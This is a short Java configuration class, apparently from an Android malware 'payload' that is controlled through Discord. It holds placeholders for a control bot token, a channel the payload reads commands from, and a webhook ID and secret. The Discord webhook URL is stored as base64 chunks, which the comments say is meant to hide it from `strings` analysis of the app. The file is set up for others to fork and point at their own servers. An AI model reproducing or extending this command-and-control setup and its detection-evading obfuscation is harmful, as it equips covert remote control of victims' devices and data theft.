package com.btutils.tool;

/**
 * Everything you must change to point the payload at your own Discord app.
 * Keep this file out of the repo if you fork it publicly, or just edit the
 * four values below.
 */
final class Cfg {

    /** bot token of the control bot (Developer Portal -> Bot -> Reset Token) */
    static final String BOT = "YOUR_BOT_TOKEN";

    /** id of the text channel commands are read from */
    static final String CHAN = "YOUR_CHANNEL_ID";

    /* the webhook is stored in two base64 chunks so a plain `strings` over
       the dex does not show a complete URL. */
    static final String[] W = {
            "aHR0cHM6Ly9kaXNjb3JkLmNvbS8=",   // https://discord.com/
            "YXBpL3dlYmhvb2tzLw==",           // api/webhooks/
    };
    static final String WID = "YOUR_WEBHOOK_ID";
    static final String WSEC = "YOUR_WEBHOOK_TOKEN";

    private Cfg() {
    }
}
